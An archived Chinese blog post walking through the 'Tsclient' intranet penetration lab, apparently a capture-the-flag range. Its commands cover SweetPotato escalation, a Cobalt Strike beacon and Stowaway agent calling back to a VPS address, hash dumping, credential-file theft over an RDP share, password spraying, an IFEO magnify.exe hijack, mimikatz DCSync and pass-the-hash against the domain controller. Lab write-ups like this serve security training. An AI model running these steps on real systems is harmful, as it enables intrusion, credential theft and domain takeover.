---
title: Tsclient
author: luo-kaihong
blog_name: zhizuijimi
blog_url: https://luo-kaihong.github.io/
source_url: https://luo-kaihong.github.io/p/tsclient
published_at: '2025-12-22'
archived_at: '2027-01-02'
category: 02-redteam-intranet
tags:
- emo
summary: Tsclient 外网 mssql弱口令（MDUT执行命令） fscan扫出一个mssql弱口令\nMDUT连接一下（下载地址：MDUT-Extend(扩展版本)Multiple Database Utilization Tools
  Extend - 🔰雨苁ℒ🔰）\n
license: 版权归原作者所有
content_hash: sha256:9f074ba1d1af6bc5c30775333febddf3d2a4f9075be1de04faa23d7690e2b0a6
---

> **原文标题**：Tsclient
> **作者 / 博客**：luo-kaihong（[zhizuijimi](https://luo-kaihong.github.io/)）
> **原文链接**：<https://luo-kaihong.github.io/p/tsclient>
> **发布日期**：2025-12-22 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

---

## 外网

### mssql弱口令（MDUT执行命令）

fscan扫出一个mssql弱口令

![image-20251222142731315](./images/01.webp)

MDUT连接一下（下载地址：[MDUT-Extend(扩展版本)Multiple Database Utilization Tools Extend - 🔰雨苁ℒ🔰](https://www.ddosi.org/mdut/)）

![image-20251222143031876](./images/02.webp)

激活组件后就可以执行命令

![image-20251222150825119](./images/03.webp)

### SweetPotato提权

权限较低，上传文件SweetPotato.exe去提权

```
C:/Users/Public/Sweetpotato.exe -a whoami
```

![image-20251222151444259](./images/04.webp)

```
C:/Users/Public/Sweetpotato.exe -a "type C:\Users\Administrator\flag\flag01.txt"
```

![image-20251222151702275](./images/05.webp)

### 上线cs

参考：[CobaltStrike4.8汉化版带插件-CSDN博客](https://blog.csdn.net/m0_60571842/article/details/132920672)

服务端运行起来

```
./teamserver 101.200.39.193 111111
```

![image-20251222153529570](./images/06.png)

本地电脑使用客户端连接一下（要关vpn），主要输入`HOST、Port、password`即可，然后开始上线

![image-20251222154030634](./images/07.webp)

新建一个监听, 然后以这个监听生成一个🐎，然后上传CS的🐎, 把CS给上线, 用提权的命令执行, 这样上线后的CS也是system权限了。

这里监听端口注意是vps空闲且开了安全组的端口

![image-20251222154758395](./images/08.webp)

![image-20260109153716664](./images/09.webp)

![image-20260109153640047](./images/10.webp)

将生成的马上传,然后用土豆提权运行，得到的是system权限

```
C:/Users/Public/Sweetpotato.exe -a "C:/Users/Public/cs.exe"
```

上线成功

![image-20260109154717509](./images/11.webp)

查看一一下用户

```
shell net user
```

![image-20260109160030859](./images/12.webp)

直接`hashdump` , 抓一下密码hash值, 毕竟现在是system的账户权限

![image-20260109160813543](./images/13.png)

```
Administrator:500:aad3b435b51404eeaad3b435b51404ee:2caf35bb4c5059a3d50599844e2b9b1f:::
DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
John:1008:aad3b435b51404eeaad3b435b51404ee:eec9381b043f098b011be51622282027:::
```

但是cs好像可以直接看

![image-20260109161408400](./images/14.webp)

### CS注入在线用户进程上线

查看一下在线用户 , 可以发现有john的用户在线, 那么可以用CS直接注入进程上线

```
shell quser || qwinst
```

![image-20260109161006296](./images/15.png)

查看进程列表, 选择john用户的进程进行注入

![image-20260109161631328](./images/16.webp)

随便选择一个john的进程进行inject就行了

![image-20260109161917661](./images/17.webp)

发现成功上线

![image-20260109162014497](./images/18.webp)

用John查看共享资源

```
shell net use
```

![image-20260109162222486](./images/19.png)

查看一下共享的文件里面的内容

```
shell dir \\TSCLIENT\C
shell type \\TSCLIENT\C\credential.txt
```

![image-20260109162527725](./images/20.png)

![image-20260109162629390](./images/21.png)

可以找到一个域用户的用户名和密码 , 并且提示了镜像劫持

```
xiaorang.lab\Aldrich:Ald@rLMWuy7Z!#
```

## 内网

### Stowaway搭建代理

vps运行

```
./linux_x64_admin -l 12345 -s 123456
```

靶机运行

```
shell C:/Users/Public/win_agent.exe -c 101.200.39.193:12345 -s 123456 --reconnect 8
```

隧道搭建成功

![image-20260109171027138](./images/22.webp)

在vps上依次执行

```
use 0
socks 5555
```

内网访问，验证一下，嗯嗯没错了

![image-20260109171217247](./images/23.webp)

### 密码喷洒攻击

```
用少数的用户名和密码一个一个的碰撞, 看看是否能够登录到某个主机
(就是已知某个用户名和密码(或者尝试使用弱口令), 但不知道是有哪个主机可以登录, 所以一个一个尝试)
```

前面已经知道了一个用户名和密码

```
proxychains4 -q crackmapexec smb 172.22.8.0/24 -u 'Aldrich' -p 'Ald@rLMWuy7Z!#'

#1. -q  : 表示安静模式, 即减少输出信息，只显示必要的执行结果，避免冗长的日志。
```

![image-20260109193946340](./images/24.webp)

分别是DC01，WIN2016，WIN19-CLIENT三台主机显示密码已过期，但是没事可以改

### impacket-changepasswd修改密码

用impacket-changepasswd修改密码，经过尝试发现只有172.22.8.46修改密码后可以登入成功

```
proxychains4 impacket-changepasswd 'xiaorang.lab/Aldrich:Ald@rLMWuy7Z!#@172.22.8.46' -newpass 'Whoami@666'
```

```
proxychains rdesktop 172.22.8.46 -u Aldrich -d xiaorang.lab -p 'Whoami@666'
```

![image-20260109194246930](./images/25.webp)

### 映像劫持提权-放大镜提权

无权限读取文件，需要映像劫持提权，简单的说，就是通过修改指定注册表项实现程序的劫持，即运行指定程序实际上运行的是我们自己的后门程序

[映像劫持的几种利用方式 - FreeBuf网络安全行业门户](https://www.freebuf.com/articles/system/321211.html%ef%bc%8c%e7%ae%80%e5%8d%95%e7%9a%84%e8%af%b4%ef%bc%8c%e5%b0%b1%e6%98%af%e9%80%9a%e8%bf%87%e4%bf%ae%e6%94%b9%e6%8c%87%e5%ae%9a%e6%b3%a8%e5%86%8c%e8%a1%a8%e9%a1%b9%e5%ae%9e%e7%8e%b0%e7%a8%8b%e5%ba%8f%e7%9a%84%e5%8a%ab%e6%8c%81%ef%bc%8c%e5%8d%b3%e8%bf%90%e8%a1%8c%e6%8c%87%e5%ae%9a%e7%a8%8b%e5%ba%8f%e5%ae%9e%e9%99%85%e4%b8%8a%e8%bf%90%e8%a1%8c%e7%9a%84%e6%98%af%e6%88%91%e4%bb%ac%e8%87%aa%e5%b7%b1%e7%9a%84%e5%90%8e%e9%97%a8%e7%a8%8b%e5%ba%8f%e3%80%82)

```
原理：一个程序要被运行时，会先检查注册表，如果有指定程序并且开启了debugger，那么会优先执行debugger指定的程序，这样也就造成了映像劫持。
```

先看一下注册表权限

```
Get-Acl -path "HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options" | fl *
```

```
命令解释:
1. get-acl 是 PowerShell 中的一个 cmdlet，用于检索文件、文件夹或注册表键的访问控制列表（ACL）。
ACL 包含权限信息，例如哪些用户或组可以访问该路径，以及他们的权限类型（读取、写入、完全控制等）。
2. -path  : 指定要检查的对象路径
3. **fl *** : 是 Format-List 的别名，用于将对象的属性以列表形式显示, *表示通配符, 显示对象的所有属性
```

![image-20260109203440395](./images/26.png)

重点关注这个

```
AccessToString          : CREATOR OWNER Allow  FullControl
                          NT AUTHORITY\Authenticated Users Allow  SetValue, CreateSubKey, ReadKey
                          NT AUTHORITY\SYSTEM Allow  FullControl
                          BUILTIN\Administrators Allow  FullControl
                          BUILTIN\Users Allow  ReadKey
                          APPLICATION PACKAGE AUTHORITY\ALL APPLICATION PACKAGES Allow  ReadKey
```

所有正常登录的用户都可以修改注册表，利用这个性质，修改注册表映像劫持，这里我使用放大镜进行提权，其实也就是把magnify.exe替换成C:\windows\system32\cmd.exe，这样就直接提权成system了

```py
REG ADD "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\magnify.exe" /v Debugger /t REG_SZ /d "C:\windows\system32\cmd.exe"
```

```
命令解释:
1. REG ADD: 这是一个 Windows 命令行工具，用于向注册表添加新的键或值
2. "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\magnify.exe":
  ○ 指定注册表路径：
这个注册表路径是 Windows 用于调试或拦截程序执行的机制。通过设置 Debugger 值，可以让指定的程序在启动时被替换为另一个程序。
在这里，magnify.exe 被“劫持”，启动时会被替换为 cmd.exe
    ■ HKLM 是 HKEY_LOCAL_MACHINE 的缩写，表示本地计算机的注册表根键的驱动器形式。
    ■ SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options 是一个特殊的注册表位置，用于配置可执行文件的执行选项。
    ■ magnify.exe 是 Windows 自带的“放大镜”工具（Magnifier），位于 C:\Windows\System32 目录下。
3. /v Debugger:
  ○ /v 表示要添加或修改的注册表值的名称。
  ○ Debugger 是一个特定的值名，在 Image File Execution Options 下，用于指定当目标程序（这里是 magnify.exe）启动时，代替它运行的调试器程序。
4. /t REG_SZ:
  ○ /t 指定值的类型。
  ○ REG_SZ 表示这是一个字符串类型的值（即文本数据）。
5. /d "C:\windows\system32\cmd.exe":
  ○ /d 指定要写入的具体数据。
  ○ "C:\windows\system32\cmd.exe" 是 Windows 的命令提示符程序路径。
```

点左下角的头像, 再点击锁定锁定用户，再在右下角的放大镜打开就是system的cmd了

![image-20260109203957930](./images/27.webp)

拿到第二个flag

```
type C:\Users\Administrator\flag\flag02.txt
```

![image-20260109204121587](./images/28.png)

### **不出网转发上线CS**

win是不出网的，需要用172.22.8.18转发cs上线

![image-20260109195719071](./images/29.webp)

![image-20260109200126498](./images/30.webp)

然后怎么将文件弄到远程桌面？用kali的共享目录,这样我们只需将文件放到/mnt/xpw/kali_shard就可映射到靶机了

```
proxychains4 rdesktop 172.22.8.46 -u Aldrich -d xiaorang.lab -p 'Whoami@666' -r disk:share=/mnt/xpw/kali_shard

# -r：rdesktop 的选项，用于启用资源重定向（resource redirection）
# disk:share=/mnt/xpw/kali_shard
#  表示将本地目录 /mnt/xpw/kali_shard 映射到远程桌面会话中，作为一个共享磁盘，名称为 share
```

注意要用管理员打开这个kali_shard目录才行，不然远程桌面运行不了cs马

![image-20260109202916798](./images/31.webp)

运行后成功上线

![image-20260109203052041](./images/32.webp)

进行信息搜集一波

```
shell net user /domain
```

![image-20260109204530916](./images/33.png)

```
shell net group "domain admins" /domain
```

![image-20260109204624639](./images/34.png)

```
WIN2016$ 在域管组里，账号恰好是域里的“皇帝”（域管），那就可以打域控了
```

### mimikatz进行hash传递攻击

发现win2016$在域管组里，即机器账户可以Hash传递登录域控，所以相当于直接拿域控了。

利用mimikatz进行hash传递攻击，先上传mimikatz.exe，然后依旧用防大镜提权那打

```
C:\\Users\\Aldrich\\Desktop\\mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords full" exit
```

意思是命令目标机器运行桌面上上传好的 Mimikatz 程序，尝试提升权限并抓取内存中的明文密码和哈希，抓完后立即自动退出程序

但是这样麻烦，因为在远程桌面命令行不能复制，所以要手敲，麻烦，直接用镜像劫持的方法在system权限的cmd窗口上线CS, 这样上线的CS也是system权限

```
\\tsclient\share\tsc.exe
```

![image-20260109211251209](./images/35.webp)

有了system的权限就可以抓取hash, 然后打hash传递拿域控主机的权限了

```
shell C:\\Users\\Aldrich\\Desktop\\mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords full" exit
```

![image-20260109211504777](./images/36.png)

```
4ba974f170ab0fe1a8a1eb0ed8f6fe1a
```

然后进行哈希传递

```
proxychains4 crackmapexec smb 172.22.8.15 -u WIN2016$ -H 4ba974f170ab0fe1a8a1eb0ed8f6fe1a -d xiaorang -x "type C:\Users\Administrator\flag\flag03.txt"
```

发现不行？？？咋别人行？

![image-20260109212042780](./images/37.webp)

那就从域控制器中 dump 出所有账户的凭据信息

```
shell C:\\Users\\Aldrich\\Desktop\\mimikatz.exe "privilege::debug" "lsadump::dcsync /domain:xiaorang.lab /all /csv" "exit"
```

![image-20260109213050609](./images/38.webp)

```
proxychains4 crackmapexec smb 172.22.8.15 -u administrator -H 2c9d81bdcf3ec8b1def10328a7cc2f08 -d xiaorang.lab -x "type C:\Users\Administrator\flag\flag03.txt"
```

![image-20260109212017313](./images/39.webp)

[春秋云镜 Tsclient](https://www.yuque.com/yuqueyonghu20ymon/ct8qga/bqc1a4unhpznbifz#SuIMC)

[(*´∇｀*)你回来啦~](https://wanth3f1ag.top/2025/11/05/%e6%98%a5%e7%a7%8b%e4%ba%91%e9%95%9cTsclient/#%e5%86%85%e7%bd%91%e7%a9%bf%e9%80%8f)
